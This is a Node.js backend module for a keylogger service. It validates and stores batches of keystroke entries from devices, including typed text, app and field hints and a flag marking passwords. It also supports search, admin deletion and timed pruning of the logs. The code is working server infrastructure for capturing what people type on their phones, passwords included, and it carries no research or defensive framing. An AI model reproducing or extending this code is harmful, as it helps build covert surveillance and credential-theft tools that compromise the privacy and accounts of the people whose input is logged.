const crypto = require('node:crypto');
const db = require('../config/database');
const { normalizeDeviceId, buildWhereClause, formatCommonMeta } = require('../utils/telemetryHelper');

const MAX_BATCH_ENTRIES = 50;
const RETENTION_DAYS = Math.max(1, Number.parseInt(process.env.KEYLOG_RETENTION_DAYS, 10) || 90);
const RETENTION_INTERVAL_MS = 6 * 60 * 60 * 1000; // Every 6 hours

let retentionTimer = null;

function formatUtcDate(ms) {
  const d = new Date(ms);
  if (Number.isNaN(d.getTime())) return null;
  return d.toISOString().replace('T', ' ').slice(0, 19);
}

function formatEntry(row) {
  if (!row) return null;
  const ts = Number(row.event_timestamp) || 0;
  return {
    id: row.id,
    packageName: row.package_name,
    appName: row.app_name || null,
    fieldHint: row.field_hint || null,
    text: row.text,
    isPassword: Boolean(row.is_password),
    timestamp: ts,
    date: row.event_date || (ts > 0 ? formatUtcDate(ts) : null),
    ...formatCommonMeta(row)
  };
}

class Keylogger {
  static insertBatch({ userId, apiKeyId = null, deviceId, brand = null, model = null, entries = [] }) {
    if (!userId) throw new Error('User ID is required');
    const cleanDeviceId = normalizeDeviceId(deviceId);
    if (!cleanDeviceId || cleanDeviceId === '__unknown__') {
      throw new Error('"deviceId" is required.');
    }
    if (!Array.isArray(entries) || entries.length === 0) {
      throw new Error('"entries" must be a non-empty array.');
    }
    if (entries.length > MAX_BATCH_ENTRIES) {
      throw new Error(`Batch exceeds maximum of ${MAX_BATCH_ENTRIES} entries (received ${entries.length}).`);
    }

    const cleanBrand = brand && String(brand).trim() ? String(brand).trim() : null;
    const cleanModel = model && String(model).trim() ? String(model).trim() : null;
    const nowIso = new Date().toISOString();

    const placeholders = [];
    const flatParams = [];

    for (let i = 0; i < entries.length; i += 1) {
      const item = entries[i];
      if (!item || typeof item !== 'object') {
        throw new Error(`Invalid entry object at index ${i}.`);
      }

      const pkg = (item.packageName ?? item.package_name ?? '').toString().trim();
      if (!pkg) {
        throw new Error(`Entry at index ${i} must include a non-empty "packageName".`);
      }

      if (typeof item.text !== 'string') {
        throw new Error(`Entry at index ${i} must include string "text".`);
      }

      const rawTs = item.timestamp ?? item.eventTimestamp ?? item.event_timestamp;
      const numTs = Number(rawTs);
      if (rawTs === undefined || rawTs === null || rawTs === '' || !Number.isFinite(numTs) || numTs <= 0) {
        throw new Error(`Entry at index ${i} must include valid numeric epoch ms "timestamp".`);
      }
      const cleanTs = Math.trunc(numTs);

      const appName = item.appName ?? item.app_name ?? null;
      const cleanAppName = appName !== null && String(appName).trim() ? String(appName).trim() : null;
      const fieldHint = item.fieldHint ?? item.field_hint ?? null;
      const cleanFieldHint = fieldHint !== null && String(fieldHint).trim() ? String(fieldHint).trim() : null;
      const isPassword = Boolean(item.isPassword ?? item.is_password) ? 1 : 0;
      const cleanDate = item.date && String(item.date).trim()
        ? String(item.date).trim()
        : formatUtcDate(cleanTs);

      placeholders.push('(?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)');
      flatParams.push(
        crypto.randomUUID(),
        userId,
        apiKeyId,
        cleanDeviceId,
        cleanBrand,
        cleanModel,
        pkg,
        cleanAppName,
        cleanFieldHint,
        item.text,
        isPassword,
        cleanTs,
        cleanDate,
        nowIso
      );
    }

    db.exec('BEGIN');
    try {
      db.prepare(`
        INSERT INTO keylogger_entries (
          id, user_id, api_key_id, device_id, brand, model,
          package_name, app_name, field_hint, text, is_password,
          event_timestamp, event_date, created_at
        )
        VALUES ${placeholders.join(', ')}
      `).run(...flatParams);
      db.exec('COMMIT');
    } catch (err) {
      db.exec('ROLLBACK');
      throw err;
    }

    return entries.length;
  }

  static query({ userId = null, query = {}, limit = 200, page = 1, includeUser = false } = {}) {
    const { whereClause, params } = buildWhereClause({
      alias: 't',
      userId,
      deviceId: query.deviceId || null,
      search: query.search || null,
      searchColumns: ['t.package_name', 't.app_name', 't.field_hint', 't.text', 't.device_id'],
      includeUserSearch: includeUser
    });

    const extraConds = [whereClause];
    const extraParams = [...params];

    if (query.packageName && String(query.packageName).trim()) {
      extraConds.push('t.package_name = ?');
      extraParams.push(String(query.packageName).trim());
    }

    const combinedWhere = extraConds.join(' AND ');
    const offset = (Math.max(1, page) - 1) * limit;
    const selectUser = includeUser ? ', u.name as user_name, u.email as user_email' : '';
    const joinUser = includeUser ? 'LEFT JOIN users u ON u.id = t.user_id' : '';

    const rows = db.prepare(`
      SELECT t.*, k.name as key_name, k.key_prefix ${selectUser}
      FROM keylogger_entries t
      LEFT JOIN api_keys k ON k.id = t.api_key_id
      ${joinUser}
      WHERE ${combinedWhere}
      ORDER BY t.event_timestamp DESC, t.created_at DESC
      LIMIT ? OFFSET ?
    `).all(...extraParams, limit, offset);

    const countRow = db.prepare(`
      SELECT COUNT(*) as count
      FROM keylogger_entries t
      ${joinUser}
      WHERE ${combinedWhere}
    `).get(...extraParams);

    return { rows, total: countRow ? countRow.count : 0 };
  }

  static deleteById(id, userId = null) {
    if (userId) {
      const res = db.prepare('DELETE FROM keylogger_entries WHERE id = ? AND user_id = ?').run(id, userId);
      return res.changes > 0;
    }
    const res = db.prepare('DELETE FROM keylogger_entries WHERE id = ?').run(id);
    return res.changes > 0;
  }

  static deleteManyAdmin(query = {}) {
    const { whereClause, params } = buildWhereClause({
      alias: 't',
      userId: query.userId || null,
      deviceId: query.deviceId || null,
      search: query.search || null,
      searchColumns: ['t.package_name', 't.app_name', 't.field_hint', 't.text', 't.device_id'],
      includeUserSearch: true
    });

    const res = db.prepare(`
      DELETE FROM keylogger_entries
      WHERE id IN (
        SELECT t.id
        FROM keylogger_entries t
        LEFT JOIN users u ON u.id = t.user_id
        WHERE ${whereClause}
      )
    `).run(...params);
    return res.changes || 0;
  }

  static pruneExpired(retentionDays = RETENTION_DAYS) {
    const days = Math.max(1, Number(retentionDays) || RETENTION_DAYS);
    const cutoffMs = Date.now() - (days * 24 * 60 * 60 * 1000);
    const cutoffIso = new Date(cutoffMs).toISOString();

    const res = db.prepare(`
      DELETE FROM keylogger_entries
      WHERE event_timestamp < ? OR created_at < ?
    `).run(cutoffMs, cutoffIso);

    const deletedCount = res.changes || 0;
    if (deletedCount > 0) {
      console.log(`[Keylogger Retention] Pruned ${deletedCount} expired keylog entry(s) older than ${days} days.`);
    }
    return { deletedCount, retentionDays: days, cutoffMs };
  }
}

function pruneExpiredKeylogs(days = RETENTION_DAYS) {
  try {
    return Keylogger.pruneExpired(days);
  } catch (err) {
    console.warn('[Keylogger Retention] Prune error:', err.message);
    return { deletedCount: 0, error: err.message };
  }
}

function startKeyloggerRetentionJob() {
  if (retentionTimer) return retentionTimer;
  retentionTimer = setInterval(() => {
    pruneExpiredKeylogs(RETENTION_DAYS);
  }, RETENTION_INTERVAL_MS);
  if (typeof retentionTimer.unref === 'function') {
    retentionTimer.unref();
  }
  return retentionTimer;
}

Keylogger.MAX_BATCH_ENTRIES = MAX_BATCH_ENTRIES;
Keylogger.RETENTION_DAYS = RETENTION_DAYS;
Keylogger.formatEntry = formatEntry;

module.exports = {
  Keylogger,
  pruneExpiredKeylogs,
  startKeyloggerRetentionJob,
  MAX_BATCH_ENTRIES,
  RETENTION_DAYS,
  formatEntry
};
